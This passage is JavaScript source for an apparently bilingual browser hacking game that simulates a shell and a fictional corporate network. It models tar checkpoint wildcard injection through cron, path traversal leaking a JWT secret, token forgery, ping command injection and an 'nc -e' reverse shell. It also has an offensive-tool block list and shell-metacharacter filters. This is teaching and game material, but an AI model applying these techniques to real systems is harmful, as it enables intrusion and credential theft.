      p = norm(c, p); var n = node(c, p);
      if (!can(c, p, 4)) return { e: base(p) + ': ' + DENIED() };
      if (!n && !isDir(c, p)) return { e: base(p) + ': ' + NOFILE() };
      if (!n || n.d) return { e: base(p) + ': ' + T('Is a directory', 'Es un directorio') };
      if (n.canary) heat(40, T('canary file touched: ', 'archivo cebo tocado: ') + base(p), 'canary');
      return { o: String(L(n.c)), n: n, p: p };
    }
    function write(c, p, text, append) {
      p = norm(c, p);
      var n = node(c, p), dir = parent(c, p), ok;
      if (isDir(c, p)) return base(p) + ': ' + T('Is a directory', 'Es un directorio');
      if (!isDir(c, dir)) return dir + ': ' + NOFILE();
      if (isWin(c)) ok = c.user === 'SYSTEM' || /svc_deploy/.test((n || node(c, dir) || {}).acl || '');
      else ok = n ? can(c, p, 2) : can(c, dir, 2);
      if (!ok) return base(p) + ': ' + DENIED();
      if (n) n.c = append ? L(n.c) + text : text;
      else S.fs[c.host][p] = isWin(c) ? { c: text, acl: 'BUDA\\svc_deploy:(F)' } : { c: text, o: c.user, m: '644' };
      return '';
    }

    /* ── Shell parsing ── */
    function lex(line, win) {
      var toks = [], cur = '', q = '', quoted = false, has = false, i, ch;
      function push() { if (has) toks.push({ v: cur, q: quoted }); cur = ''; quoted = has = false; }
      for (i = 0; i < line.length; i++) {
        ch = line[i];
        if (q) {
          if (ch === q) q = '';
          else if (ch === '\\' && q === '"' && !win && /["\\$]/.test(line[i + 1] || '')) cur += line[++i];
          else cur += ch;
          continue;
        }
        if (ch === '"' || ch === "'") { q = ch; has = quoted = true; continue; }
        if (ch === '\\' && !win) { if (i + 1 < line.length) { cur += line[++i]; has = true; } continue; }
        if (/\s/.test(ch)) { push(); continue; }
        if (ch === '#' && !has) break;
        if (/[;|&<>]/.test(ch)) {
          var fd = (ch === '>' && /^[12]$/.test(cur)) ? cur : ''; if (fd) { cur = ''; has = false; }
          push(); var op = ch; if (line[i + 1] === ch || (ch === '>' && line[i + 1] === '&')) op += line[++i];
          toks.push({ op: op, fd: fd }); continue;
        }
        cur += ch; has = true;
      }
      if (q) return null;
      push(); return toks;
    }
    function expand(c, toks) {
      var r = [];
      toks.forEach(function (t) {
        var v = t.q ? t.v : t.v.replace(/\$\{?HOME\}?/g, home(c));
        if (!t.q && v.indexOf('*') > -1 && v[0] !== '-') {
          var p = norm(c, v), dir = parent(c, p), re = globRe(base(p));
          var m = can(c, dir, 4) ? kids(c, dir).filter(function (k) { return re.test(k) && k[0] !== '.'; }) : [];
          if (m.length) { var pre = v.slice(0, v.length - base(v).length); m.forEach(function (k) { r.push(pre + k); }); return; }
        }
        r.push(v);
      });
      return r;
    }
    function run(c, line) {
      var toks = lex(line, isWin(c)), o = '', e = '';
      if (!toks) return { o: '', e: T('unterminated quote', 'comilla sin cerrar') };
      var cmd = [], stdin = null, redir = null, skip = false, i;
      function flush(op) {
        var ok = true;
        if (cmd.length && !skip) {
          var r = call(c, expand(c, cmd), stdin) || {}, so = r.o || '', se = r.e || '';
          ok = !se; stdin = null;
          if (redir && redir.fd === '2') se = '';
          else if (redir) {
            if (redir.f !== '/dev/null') { var we = write(c, redir.f, so && !/\n$/.test(so) ? so + '\n' : so, redir.op === '>>'); if (we) { se = we; ok = false; } }
            so = '';
          }
          if (op === '|') stdin = so;
          else if (so) o += (o && !/\n$/.test(o) ? '\n' : '') + so;
          if (se) e += (e ? '\n' : '') + se;
        }
        if (op === '&&') skip = skip || !ok; else if (op === '||') skip = ok; else skip = false;
        cmd = []; redir = null;
      }
      for (i = 0; i < toks.length; i++) {
        var t = toks[i], nx = toks[i + 1];
        if (!t.op) { cmd.push(t); continue; }
        if (t.op === '>&') { i++; continue; }
        if (/^[<>]/.test(t.op)) {
          if (!nx || nx.op) return { o: o, e: T('syntax error near ', 'error de sintaxis cerca de ') + t.op };
          if (t.op[0] === '>') redir = { op: t.op, f: nx.v, fd: t.fd }; else stdin = read(c, nx.v).o || '';
          i++; continue;
        }
        flush(t.op);
      }
      flush('');
      return { o: o, e: e };
    }
    function call(c, a, stdin) {
      var n = a[0], win = isWin(c), low = win ? n.toLowerCase() : n;
      var fn = own(win ? WIN : c.host === 'void' ? VOID : NIX, low) || own(META, low) || (!win && own(COMMON, low));
      if (fn) return fn(c, a.slice(1), stdin);
      if (!win && n.indexOf('/') > -1) return execFile(c, a);
      if (win && /mimikatz|rubeus|sharphound|seatbelt|winpeas|procdump/i.test(n)) { heat(45, T('LOTUS-EYE: known offensive tool', 'LOTUS-EYE: herramienta ofensiva conocida'), 'tool'); return { e: T('Operation blocked: potentially unwanted software.', 'Operación bloqueada: software potencialmente no deseado.') }; }
      return { e: n + ': ' + T('command not found', 'orden no encontrada') };
    }
    function execFile(c, a) {
      var p = norm(c, a[0]), n = node(c, p);
      if (!n || n.d) return { e: a[0] + ': ' + NOFILE() };
      if (!can(c, p, 1)) return { e: a[0] + ': ' + DENIED() };
      if (n.c === ELF_BASH) return bash(c, a.slice(1), p);
      if (n.c === ELF_TRAP) { heat(30, T('honey-binary executed: lotus-diag', 'binario trampa ejecutado: lotus-diag'), 'trap'); return { o: 'lotus-diag: thank you for your curiosity' }; }
      return script(c, p);
    }
    var depth = 0;
    function script(c, f) {
      var r = read(c, f), o = '', e = ''; if (r.e) return r;
      if (depth > 4) return { e: T('too many levels', 'demasiados niveles') };
      var sub = { host: c.host, user: c.user, cwd: c.cwd }; depth++;
      try {
        r.o.split('\n').slice(0, 40).forEach(function (l) { if (!l.trim() || l[0] === '#') return; var x = run(sub, l); if (x.o) o += x.o.replace(/\n?$/, '\n'); if (x.e) e += x.e + '\n'; });
      } finally { depth--; }
      return { o: o, e: e.trim() };
    }
    function bash(c, a, p) {
      var ci = a.indexOf('-c'); if (ci > -1) return run({ host: c.host, user: c.user, cwd: c.cwd }, a[ci + 1] || '');
      var f = a.filter(function (x) { return x[0] !== '-'; })[0]; if (f) return script(c, f);
      var n = node(c, p);
      if (a.indexOf('-p') > -1 && n && n.m.length === 4 && (+n.m[0] & 4) && n.o === 'root' && c.user !== 'root' && c.up) {
        c.up.push(c.user); c.user = 'root'; advance(3);
      }
      return {};
    }
    function open(host, user, cwd) { S.sess.push({ host: host, user: user, cwd: cwd, up: [] }); S.cur = S.sess.length - 1; }

    /* ── Network time: cron on edge, updater on fs01 ── */
    function pass(sec) {
      sec = Math.max(0, Math.min(36000, sec | 0));
      var ticks = Math.floor((S.clock + sec) / 300) - Math.floor(S.clock / 300);
      S.clock += sec;
      for (var i = 0; i < Math.min(ticks, 3); i++) { cron(); updater(); }
    }
    function spoolJunk() { return kids({ host: 'edge' }, SPOOL).filter(function (k) { return !/^probe-\d+\.dat$/.test(k); }); }
    function cron() {
      var files = kids({ host: 'edge' }, SPOOL), pre = '--checkpoint-action=exec=', act = files.filter(function (f) { return f.indexOf(pre) === 0; })[0];
      if (S.f.rotated && spoolJunk().length) heat(12, T('integrity sweep: unknown files in spool', 'barrido de integridad: archivos extraños en el spool'), 'sweep');
      S.f.rotated = spoolJunk().length ? 1 : 0;
      if (act && files.some(function (f) { return /^--checkpoint(=\d+)?$/.test(f); })) run({ host: 'edge', user: 'root', cwd: SPOOL }, act.slice(pre.length));
    }
    function updater() {
      var v = S.v, p = LOTUS + '\\' + v.dll, n = own(S.fs.fs01, p);
      if (!n || S.f.system || !n.imp) return;
      var im = n.imp, log = S.fs.fs01[LOTUS + '\\updater.log'];
      function fail(h, why, l, id) { heat(h, 'LOTUS-EYE: ' + why, id || 'beat'); log.c += l + '\n'; delete S.fs.fs01[p]; }
      if (im.export !== v.exp) return fail(12, T('updater crashed', 'el updater se cerró'), v.dll + '!' + v.exp + ': entry point not found', 'crash');
      if (im.channel !== 'smb') return fail(20, T('outbound traffic from fs01', 'tráfico saliente desde fs01'), 'EGRESS-DENY ' + im.channel, 'out');
      if (im.pipe !== v.pipe) return fail(20, T('pipe outside baseline: ', 'pipe fuera de la línea base: ') + im.pipe, 'pipe alert: ' + im.pipe, 'pipe');
      if (!(im.sleep >= v.minSleep)) return fail(22, T('beaconing: interval too short', 'beaconing: intervalo demasiado corto'), 'beacon alert: interval');
      if (!(im.jitter >= v.minJitter)) return fail(22, T('beaconing: too regular', 'beaconing: demasiado regular'), 'beacon alert: jitter');
      S.f.system = 1;
      say('[+] ' + T('callback on pipe ', 'conexión por el pipe ') + v.pipe + ' — NT AUTHORITY\\SYSTEM @ BUDA-FS01', 'ok');
      open('fs01', 'SYSTEM', 'C:\\Windows\\System32'); advance(6);
    }

    function flag(a, names) { for (var i = 0; i < a.length; i++) if (names.indexOf(a[i]) > -1) return a[i + 1]; }
    function rest(a, withVal) { var r = []; for (var i = 0; i < a.length; i++) { if (withVal.indexOf(a[i]) > -1) i++; else if (a[i][0] !== '-') r.push(a[i]); } return r; }
    function usage(n) { return { e: T('usage:\n', 'uso:\n') + MAN[n] }; }
    function input(c, a, stdin) { if (!a.length) return { o: stdin || '' }; var o = '', e = ''; a.forEach(function (f) { var r = read(c, f); if (r.e) e += r.e + '\n'; else o += r.o; }); return { o: o, e: e.trim() }; }
    function lines(s) { var l = s.split('\n'); if (l[l.length - 1] === '') l.pop(); return l; }
    function toolsOf(c) { return isWin(c) ? Object.keys(WIN) : Object.keys(c.host === 'void' ? VOID : NIX).concat(Object.keys(COMMON)); }

    /* ── Commands available everywhere ── */
    var META = {
      help: function (c) {
        return { o: T('here:    ', 'aquí:    ') + toolsOf(c).filter(function (k) { return !own(ALIAS, k); }).sort().join(' ') + '\n' + T('always:  ', 'siempre: ') + 'mission hint hints man open status sessions bg exit clear reset' };
      },
      man: function (c, a) { if (!a[0]) return { o: 'man: ' + Object.keys(MAN).join(' ') }; var m = own(MAN, a[0]); return m ? { o: m } : { e: T('No manual entry for ', 'Sin manual para ') + a[0] }; },
      mission: function () { return { o: (S.stage + 1) + '/' + STAGES.length + '  ' + L(STAGES[S.stage].name) + '\n' + L(STAGES[S.stage].obj) }; },
      status: function () { return { o: T('trace ', 'rastreo ') + S.heat + '/100   ' + T('burned ', 'quemado ') + S.burns + '   ' + T('hints ', 'pistas ') + S.hints }; },
      hint: function () {
        var h = HINTS[S.stage], i = S.hintAt[S.stage] || 0;
        if (i >= h.length) { koan(T('You already have everything I know.  hints  repeats it.', 'Ya tienes todo lo que sé.  hints  lo repite.')); return {}; }
        S.hintAt[S.stage] = i + 1; S.hints++; koan('(' + (i + 1) + '/' + h.length + ') ' + L(h[i])); return {};
      },
      hints: function () { HINTS[S.stage].slice(0, S.hintAt[S.stage] || 0).forEach(function (h) { koan(L(h)); }); return {}; },
      sessions: function (c, a) {
        if (a.length) { var i = parseInt(a[a.length - 1], 10); if (!S.sess[i]) return { e: T('no such session', 'no existe esa sesión') }; S.cur = i; return {}; }
        return { o: S.sess.map(function (s, i) { return (i === S.cur ? '* ' : '  ') + i + '  ' + s.user + '@' + s.host; }).join('\n') };
      },
      bg: function () { S.cur = 0; return {}; },
      exit: function (c) {
        if (c.up && c.up.length) { c.user = c.up.pop(); return {}; }
        if (S.cur === 0) return { e: T('This is your own machine. Nowhere to go but in.', 'Esta es tu máquina. Solo se puede ir hacia adentro.') };
        if (S.sess.splice(S.cur, 1)[0].user === 'SYSTEM') S.f.system = 0;
        S.cur = 0; return {};
      },
      open: function () { return {}; },
      cut: function (c, a) {
        if (!S.hunt) return { e: T('Nobody is tracing you right now.', 'Ahora mismo nadie te está rastreando.') };
        if (a[0] !== S.hunt) return { e: T('wrong probe id', 'id de sonda incorrecto') };
        S.hunt = 0; S.heat = Math.max(0, S.heat - 15); S.cuts = (S.cuts || 0) + 1;
        say('[+] ' + T('probe cut. trace -15', 'sonda cortada. rastreo -15'), 'ok');
        say('KRISTAL@lotus-eye> ' + T('...fine. I have all night.', '...está bien. Tengo toda la noche.'), 'mara'); return {};
      },
      disconnect: function () {
        if (!S.f.locked) return { e: T('Not yet. The vault is still open.', 'Todavía no. La bóveda sigue abierta.') };
        finish(); return {};
      }
    };

    /* ── Linux userland ── */
    var COMMON = {
      pwd: function (c) { return { o: c.cwd }; },
      whoami: function (c) { return { o: c.user }; },
      id: function (c) { var u = { root: 0, ghost: 1000, telemetry: 998, mirror: 1001 }[c.user]; return { o: 'uid=' + u + '(' + c.user + ') gid=' + u + '(' + c.user + ')' }; },
      hostname: function (c) { return { o: c.host }; },
      uname: function (c) { return { o: 'Linux ' + c.host + ' 6.8.0-lotus x86_64 GNU/Linux' }; },
      cd: function (c, a) { var p = norm(c, a[0] || '~'); if (!isDir(c, p)) return { e: 'cd: ' + (a[0] || p) + ': ' + NOFILE() }; if (!can(c, p + '/.', 4)) return { e: 'cd: ' + DENIED() }; c.cwd = p; return {}; },
      ls: function (c, a) {
        var f = a.filter(function (x) { return /^-[a-zA-Z1]+$/.test(x); }).join(''), t = a.filter(function (x) { return !/^-[a-zA-Z1]+$/.test(x); }), o = [], e = [], long = /l/.test(f);
        if (!t.length) t = ['.'];
        function row(p, name) {
          if (!long) return name;
          var n = node(c, p) || { d: 1, o: 'root', m: '755' }, m = n.m.length === 4 ? n.m : '0' + n.m, s = n.d ? 'd' : '-';
          [1, 2, 3].forEach(function (i) { var b = +m[i]; s += (b & 4 ? 'r' : '-') + (b & 2 ? 'w' : '-') + (i === 1 && (+m[0] & 4) ? 's' : (b & 1 ? 'x' : '-')); });
          return s + ' ' + pad(n.o, 10) + pad(n.d ? 4096 : String(L(n.c)).length, 7) + name;
        }
        t.forEach(function (x) {
          var p = norm(c, x);
          if (!node(c, p) && !isDir(c, p)) { e.push('ls: ' + x + ': ' + NOFILE()); return; }
          if (!isDir(c, p)) { o.push(row(p, x)); return; }
          if (!can(c, p, 4)) { e.push('ls: ' + x + ': ' + DENIED()); return; }
          if (t.length > 1) o.push(x + ':');
          o.push(kids(c, p).filter(function (n) { return n[0] !== '.' || /a/i.test(f); }).map(function (n) { return row((p === '/' ? '' : p) + '/' + n, n); }).join(long || /1/.test(f) ? '\n' : '  '));
        });
        return { o: o.join('\n'), e: e.join('\n') };
      },
      cat: function (c, a, i) { return input(c, a.filter(function (x) { return x !== '-'; }), i); },
      echo: function (c, a) { var fl = /^-[en]+$/.test(a[0] || '') ? a[0] : '', s = (fl ? a.slice(1) : a).join(' '); if (/e/.test(fl)) s = s.replace(/\\n/g, '\n').replace(/\\t/g, '\t'); return { o: s + (/n/.test(fl) ? '' : '\n') }; },
      printf: function (c, a) { return { o: (a[0] || '').replace(/\\n/g, '\n').replace(/%s/g, function () { return a[1] || ''; }) }; },
      touch: function (c, a) {
        var dd = a.indexOf('--'), f = dd > -1 ? a.slice(dd + 1) : a, e = [];
        f.forEach(function (x) { if (dd < 0 && x[0] === '-') { e.push('touch: ' + T('unrecognized option ', 'opción no reconocida ') + "'" + x + "'"); return; } if (!node(c, norm(c, x))) { var w = write(c, x, ''); if (w) e.push('touch: ' + w); } });
        return { e: e.join('\n') };
      },
      rm: function (c, a) {
        var dd = a.indexOf('--'), f = dd > -1 ? a.slice(dd + 1) : a.filter(function (x) { return !/^-[rfv]+$/.test(x); }), e = [];
        f.forEach(function (x) {
          if (dd < 0 && x[0] === '-') { e.push('rm: ' + T('unrecognized option ', 'opción no reconocida ') + "'" + x + "'"); return; }
          var p = norm(c, x), n = node(c, p);
          if (!n || n.d) { e.push('rm: ' + x + ': ' + NOFILE()); return; }
          if (!can(c, parent(c, p), 2)) { e.push('rm: ' + x + ': ' + DENIED()); return; }
          delete S.fs[c.host][p];
        });
        return { e: e.join('\n') };
      },
      cp: function (c, a) {
        a = a.filter(function (x) { return x[0] !== '-'; }); var r = read(c, a[0] || ''); if (r.e) return { e: 'cp: ' + r.e };
        var d = norm(c, a[1] || '.'); if (isDir(c, d)) d = (d === '/' ? '' : d) + '/' + base(r.p);
        var raw = r.n.c, w = write(c, d, r.o); if (w) return { e: 'cp: ' + w };
        var n = node(c, d); n.c = raw; n.m = r.n.m.slice(-3); if (r.n.imp) n.imp = r.n.imp; return {};
      },
      mv: function (c, a) { var s = a.filter(function (x) { return x[0] !== '-'; })[0] || '', r = COMMON.cp(c, a); return r.e ? r : COMMON.rm(c, ['--', s]); },
      mkdir: function (c, a) { a = a.filter(function (x) { return x[0] !== '-'; }); var p = norm(c, a[0] || ''); if (!a[0] || node(c, p)) return { e: 'mkdir: ' + T('invalid name', 'nombre no válido') }; if (!node(c, parent(c, p)) || !can(c, parent(c, p), 2)) return { e: 'mkdir: ' + DENIED() }; S.fs[c.host][p] = { d: 1, o: c.user, m: '755' }; return {}; },
      chmod: function (c, a) {
        var m = a[0] || '', e = [];
        a.slice(1).forEach(function (x) {
          var n = node(c, norm(c, x)); if (!n) { e.push('chmod: ' + x + ': ' + NOFILE()); return; }
          if (c.user !== 'root' && n.o !== c.user) { e.push('chmod: ' + x + ': ' + T('Operation not permitted', 'Operación no permitida')); return; }
          if (/^[0-7]{3,4}$/.test(m)) { n.m = m.length === 4 && m[0] === '0' ? m.slice(1) : m; return; }
          var s = m.match(/^([ugoa]*)([+-])([rwxs]+)$/); if (!s) { e.push('chmod: ' + T('invalid mode', 'modo no válido')); return; }
          var d = (n.m.length === 4 ? n.m : '0' + n.m).split('').map(Number), who = !s[1] || /a/.test(s[1]) ? 'ugo' : s[1], add = s[2] === '+';
          s[3].split('').forEach(function (b) {
            if (b === 's') { if (/u/.test(who)) d[0] = add ? d[0] | 4 : d[0] & ~4; return; }
            var bit = { r: 4, w: 2, x: 1 }[b];
            ['u', 'g', 'o'].forEach(function (w, i) { if (who.indexOf(w) > -1) d[i + 1] = add ? d[i + 1] | bit : d[i + 1] & ~bit; });
          });
          n.m = d[0] ? d.join('') : d.slice(1).join('');
        });
        return { e: e.join('\n') };
      },
      grep: function (c, a, i) {
        var f = a.filter(function (x) { return /^-[a-zA-Z]+$/.test(x); }).join(''), r = a.filter(function (x) { return !/^-[a-zA-Z]+$/.test(x); }), pat = r.shift(), re, o = [];
        if (pat === undefined) return { e: 'grep: ' + T('missing pattern', 'falta el patrón') };
        try { re = new RegExp(pat, /i/.test(f) ? 'i' : ''); } catch (x) { return { e: 'grep: ' + T('invalid pattern', 'patrón no válido') }; }
        function scan(text, label) { lines(text).forEach(function (l, n) { if (re.test(l) !== /v/.test(f)) o.push((label ? label + ':' : '') + (/n/.test(f) ? (n + 1) + ':' : '') + l); }); }
        if (!r.length && !/r/i.test(f)) { scan(i || '', ''); return { o: o.join('\n') }; }
        (r.length ? r : ['.']).forEach(function (x) {
          var p = norm(c, x);
          if (/r/i.test(f) && isDir(c, p)) Object.keys(S.fs[c.host]).forEach(function (k) { var n = node(c, k); if (k.indexOf(p === '/' ? '/' : p + '/') === 0 && !n.d && n.c[0] !== '\x7f' && can(c, k, 4)) scan(String(L(n.c)), k); });
          else { var q = read(c, x); if (!q.e) scan(q.o, r.length > 1 ? x : ''); }
        });
        return { o: o.join('\n') };
      },
      head: function (c, a, i) { var n = parseInt(flag(a, ['-n']) || 10, 10), r = input(c, rest(a, ['-n']), i); r.o = lines(r.o).slice(0, n).join('\n'); return r; },
      tail: function (c, a, i) { var n = parseInt(flag(a, ['-n']) || 10, 10), r = input(c, rest(a, ['-n']), i); r.o = lines(r.o).slice(-n).join('\n'); return r; },
      wc: function (c, a, i) { var r = input(c, rest(a, []), i); r.o = String(lines(r.o).length); return r; },
      sort: function (c, a, i) { var r = input(c, rest(a, []), i); r.o = lines(r.o).sort().join('\n'); return r; },
      rev: function (c, a, i) { var r = input(c, a, i); r.o = lines(r.o).map(rev).join('\n'); return r; },
      base64: function (c, a, i) { var r = input(c, rest(a, []), i); try { r.o = /(^|\s)(-d|--decode)/.test(a.join(' ')) ? atob(r.o.trim()) : btoa(r.o); } catch (x) { return { e: T('base64: invalid input', 'base64: entrada no válida') }; } return r; },
      strings: function (c, a) { var r = read(c, a[0] || ''); if (r.e) return r; if (r.o === ELF_TRAP) return { o: '/lib64/ld-linux-x86-64.so.2\nsetuid\nsyslog\nhoneybin: alert uid=%d tty=%s\nthank you for your curiosity' }; return { o: r.o.replace(/[^\x20-\x7e\n]/g, '') }; },
      file: function (c, a) { var r = read(c, a[0] || ''); return r.e ? r : { o: a[0] + ': ' + (r.o[0] === '\x7f' ? 'ELF 64-bit LSB executable' : r.n.imp ? 'simulated implant (' + r.n.imp.format + ')' : 'ASCII text') }; },
      find: function (c, a) {
        var p = norm(c, a[0] && a[0][0] !== '-' ? a[0] : '.'), nm = flag(a, ['-name', '-iname']), pm = flag(a, ['-perm']), us = flag(a, ['-user']), ty = flag(a, ['-type']), wr = a.indexOf('-writable') > -1, re = nm && globRe(nm);
        return { o: Object.keys(S.fs[c.host]).filter(function (k) {
          var n = node(c, k);
          if (k !== p && k.indexOf(p === '/' ? '/' : p + '/') !== 0) return false;
          if (!can(c, parent(c, k), 4)) return false;
          if ((re && !re.test(base(k))) || (us && n.o !== us) || (wr && !can(c, k, 2))) return false;
          if (ty && (ty === 'd') !== !!n.d) return false;
          return !pm || (/s|[46]0{3}/.test(pm) && n.m.length === 4 && !!(+n.m[0] & 4));
        }).sort().join('\n') };
      },
      sleep: function (c, a) { var n = parseInt(a[0], 10); if (!(n > 0)) return usage('sleep'); pass(n); return { o: '... ' + n + 's' }; },
      sh: function (c, a) { return bash(c, a, '/bin/sh'); },
      bash: function (c, a) { return bash(c, a, '/bin/bash'); },
      nano: function () { return { e: T("no editor here. Use:  echo 'text' > file", "aquí no hay editor. Usa:  echo 'texto' > archivo") }; }
    };
    COMMON.vim = COMMON.vi = COMMON.nano;

    /* ── edge (Linux target) ── */
    var NIX = {
      ip: function () { return { o: '1: lo    127.0.0.1/8\n2: eth0  ' + EDGE + '/24      # public\n3: eth1  172.16.50.10/24   # internal' }; },
      arp: function () { return { o: 'buda-fs01 (' + FS + ') at 00:50:56:0a:15 on eth1\nbuda-dc01 (' + DC + ') at 00:50:56:0a:05 on eth1' }; },
      ss: function () { return { o: 'LISTEN 0.0.0.0:22     sshd\nLISTEN 0.0.0.0:80     nginx\nLISTEN 0.0.0.0:' + S.v.port + '  python3 app.py' }; },
      ps: function () { return { o: 'root       1  init\nroot     412  cron -f\nroot     530  lotus-agent --policy /opt/lotus/policy.yml\ntelemet+ 611  python3 ' + TELE + '/app.py' }; },
      env: function (c) { return { o: 'USER=' + c.user + '\nHOME=' + home(c) + (c.user === 'telemetry' ? '\nJWT_SECRET=' + S.v.secret : '') }; },
      crontab: function () { return { e: T('no crontab for this user', 'no hay crontab para este usuario') }; },
      sudo: function (c) { if (c.user === 'root') return {}; heat(4, T('sudo denied and reported', 'sudo denegado y notificado'), 'sudo'); return { e: c.user + T(' is not in the sudoers file.', ' no está en el archivo sudoers.') }; },
      su: function () { heat(3, T('failed su', 'su fallido'), 'su'); return { e: T('su: Authentication failure', 'su: Fallo de autenticación') }; },
      'lotus-diag': function (c) { return execFile(c, ['/usr/local/bin/lotus-diag']); },
      curl: function () { return { e: T('curl: use it from your own machine (bg)', 'curl: úsalo desde tu máquina (bg)') }; },
      nc: function (c, a) { var r = rest(a, ['-e', '-c']); if (r.length < 2) return usage('nc'); return callback(c, r[0], parseInt(r[1], 10), a.indexOf('-e') > -1 || a.indexOf('-c') > -1); },
      loot: lootCmd
    };
    NIX.ifconfig = NIX.ip; NIX.netstat = NIX.ss; NIX.ncat = NIX.nc;
    function callback(c, host, port, shell) {
      var timeout = { e: 'nc: ' + T('connection timed out', 'tiempo de conexión agotado') };
      if (host !== ME) return timeout;
      if (port !== 443) { heat(8, 'EGRESS-DENY tcp/' + port, 'egress'); return timeout; }
      if (S.f.listen !== 443) return { e: 'nc: ' + T('connection refused', 'conexión rechazada') };
      if (!shell) return {};
      S.f.listen = 0; say('[+] ' + T('connection from ', 'conexión desde ') + EDGE, 'ok');
      open('edge', c.user, c.cwd); advance(2); return {};
    }
    function lootCmd(c, a) {
      if (!a[0]) return usage('loot');
      var r = read(c, a[0]); if (r.e) return { e: 'loot: ' + r.e };
      if (r.n.kb > 1024) return { e: T('loot: too big. man exfil', 'loot: demasiado grande. man exfil') };
      S.fs.void['/home/ghost/loot/' + base(r.p)] = { c: r.n.c, o: 'ghost', m: '644' };
      return { o: '-> /home/ghost/loot/' + base(r.p) };
    }

    /* ── HTTP on edge ── */
    function onboarding() {
      return T('Service accounts -- password rule\n  1. one word from our public manifesto, exactly as written there\n  2. the year the password was set\n  3. one symbol\nEasy to remember. Impossible to guess. Right?', 'Cuentas de servicio -- regla de contraseñas\n  1. una palabra de nuestro manifiesto público, tal como está escrita\n  2. el año en que se puso la contraseña\n  3. un símbolo\nFácil de recordar. Imposible de adivinar. ¿Verdad?');
    }
    function intranet(port, path, opt) {
      function res(s, b, v) { return { s: s, h: 'Microsoft-IIS/10.0', b: b, v: v }; }
      if (!(opt.proxy && S.f.tunnel)) return { e: T('no route to the internal network', 'sin ruta a la red interna') };
      if (port !== 80) return { e: T('connection refused', 'conexión rechazada') };
      if (!opt.user) return res('401 Unauthorized', T('BUDA intranet -- sign in with your domain account', 'Intranet BUDA -- entra con tu cuenta de dominio'), 'login');
      if (!login(opt.user, opt.pass)) return res('401 Unauthorized', T('Wrong user or password', 'Usuario o contraseña incorrectos'), 'login');
      if (path === '/') return res('200 OK', T('Pages:\n/onboarding\n/wall', 'Páginas:\n/onboarding\n/wall'), 'intra');
      if (path === '/onboarding') return res('200 OK', onboarding(), 'intra');
      if (path === '/wall') return res('200 OK', S.log.map(function (e) { return '+' + e.n + '  ' + e.why; }).join('\n') || T('Nothing to report. A calm night.', 'Nada que reportar. Una noche tranquila.'), 'wall');
      return res('404 Not Found', 'not found', 'intra');
    }
    function http(url, hdrs, opt) {
      var m = url.match(/^(?:http:\/\/)?([^\/:?]+)(?::(\d+))?([^?]*)(?:\?(.*))?$/), v = S.v;
      if (m && /^(intranet\.buda\.void|172\.16\.50\.21|buda-fs01(\.buda\.void)?)$/i.test(m[1])) return intranet(+(m[2] || 80), (m[3] || '/').replace(/(.)\/$/, '$1'), opt || {});
      if (!m || (m[1] !== EDGE && m[1] !== 'edge.buda-sys.void')) return { e: T('curl: could not reach host', 'curl: no se pudo alcanzar el host') };
      var port = +(m[2] || 80), path = m[3] || '/', q = {}, bad = false;
      (m[4] || '').split('&').forEach(function (kv) { var i = kv.indexOf('='); if (i < 0) return; try { q[kv.slice(0, i)] = decodeURIComponent(kv.slice(i + 1).replace(/\+/g, ' ')); } catch (x) { bad = true; } });
      function res(s, b) { return { s: s, h: port === 80 ? 'nginx' : 'lotus-collector/2.1', b: b }; }
      if (bad) return res('400 Bad Request', 'bad encoding');
      if (port === 80) {
        if (path === '/' || path === '/index.html') return res('200 OK', L(SITE));
        if (path === '/robots.txt') return res('200 OK', 'User-agent: *\nDisallow: /changelog.txt');
        if (path === '/changelog.txt') return res('200 OK', T('#447 collector moved away from 8080 to an unregistered port, far above 40000.\n     Nobody scans up there. Our IDS does notice anyone in a hurry, though.\n#441 report endpoint: path traversal fixed (one-line patch).', '#447 colector movido del 8080 a un puerto sin registrar, muy por encima del 40000.\n     Nadie escanea ahí arriba. Eso sí, nuestro IDS nota a quien va con prisa.\n#441 endpoint de reportes: path traversal corregido (parche de una línea).'));
        return res('404 Not Found', 'not found');
      }
      if (port !== v.port) return { e: T('curl: (7) connection refused', 'curl: (7) conexión rechazada') };
      advance(1); path = path.replace(/(.)\/$/, '$1');
      if (path === '/' || path === '/api' || path === '/api/v1') return res('200 OK', '{"service":"lotus-collector","endpoints":["/api/v1/status","/api/v1/report?file=daily.txt","/api/v1/diag"]}');
      if (path === '/api/v1/status') return res('200 OK', '{"ok":true,"user":"telemetry","root":"' + TELE + '/reports/"}');
      if (path === '/api/v1/report') {
        if (!q.file) return res('400 Bad Request', '{"error":"file"}');
        if (q.file[0] === '/') { heat(5, T('absolute path in report', 'ruta absoluta en report'), 'path'); return res('400 Bad Request', '{"error":"bad path"}'); }
        var f = q.file.replace(/\.\.\//g, ''); if (q.file !== f && f.indexOf('../') < 0) heat(6, T('WAF: traversal pattern', 'WAF: patrón de traversal'), 'wall');
        var c = { host: 'edge', user: 'telemetry', cwd: TELE + '/reports' }, p = norm(c, f);
        if (p === '/proc/self/cmdline') return res('200 OK', 'python3 ' + TELE + '/app.py');
        if (p === '/proc/self/environ') return res('200 OK', 'USER=telemetry HOME=' + TELE + ' JWT_SECRET=' + v.secret);
        var r = read(c, f); return r.e ? res('500 Internal Server Error', '{"error":"' + r.e + '"}') : res('200 OK', r.o);
      }
      if (path === '/api/v1/diag') {
        var au = (hdrs.authorization || '').replace(/^Bearer\s+/i, '').trim().split('.'), cl;
        if (au.length !== 3) return res('401 Unauthorized', '{"error":"token required"}');
        if (b64u(hmac(v.secret, au[0] + '.' + au[1])) !== au[2]) { heat(7, T('invalid token signature', 'firma de token no válida'), 'token'); return res('401 Unauthorized', '{"error":"bad signature"}'); }
        try { cl = JSON.parse(unb64u(au[1])) || {}; } catch (x) { return res('401 Unauthorized', '{"error":"bad token"}'); }
        if (cl.aud !== 'edge') return res('401 Unauthorized', '{"error":"invalid audience"}');
        if (cl.role !== 'operator') return res('403 Forbidden', '{"error":"role"}');
        if (!q.host) return res('400 Bad Request', '{"error":"host"}');
        if (/[ ;&\n]/.test(q.host)) { heat(6, T('WAF: shell metacharacter', 'WAF: metacarácter de shell'), 'shell'); return res('400 Bad Request', '{"error":"no shell tricks"}'); }
        var i = q.host.indexOf('|'), sub = q.host.match(/\$\((.+)\)|`(.+)`/), inj = sub ? (sub[1] || sub[2]) : i > -1 ? q.host.slice(i + 1).replace(/^\|/, '') : '';
        if (!inj) return res('200 OK', 'PING ' + q.host + ': 1 packets transmitted, 1 received');
